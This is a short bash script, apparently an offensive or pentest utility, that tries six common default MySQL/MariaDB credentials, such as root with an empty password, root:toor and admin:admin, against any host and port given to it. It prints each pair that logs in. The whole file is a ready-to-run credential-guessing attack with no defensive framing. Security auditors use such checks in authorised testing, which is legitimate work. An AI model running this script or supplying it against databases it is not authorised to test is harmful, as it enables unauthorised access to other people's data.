#!/usr/bin/env bash
# Tries a short list of common default MySQL/MariaDB creds against a target.
# Usage: mysql-default-creds.sh <host> [port]
set -uo pipefail
host="$1"; port="${2:-3306}"

pairs=(
  "root:"
  "root:root"
  "root:password"
  "root:toor"
  "admin:admin"
  "mysql:mysql"
)

for pair in "${pairs[@]}"; do
  user="${pair%%:*}"; pass="${pair#*:}"
  if mysql -h "$host" -P "$port" -u "$user" --password="$pass" -e 'select 1;' >/dev/null 2>&1; then
    echo "SUCCESS: $user:$pass"
  fi
done
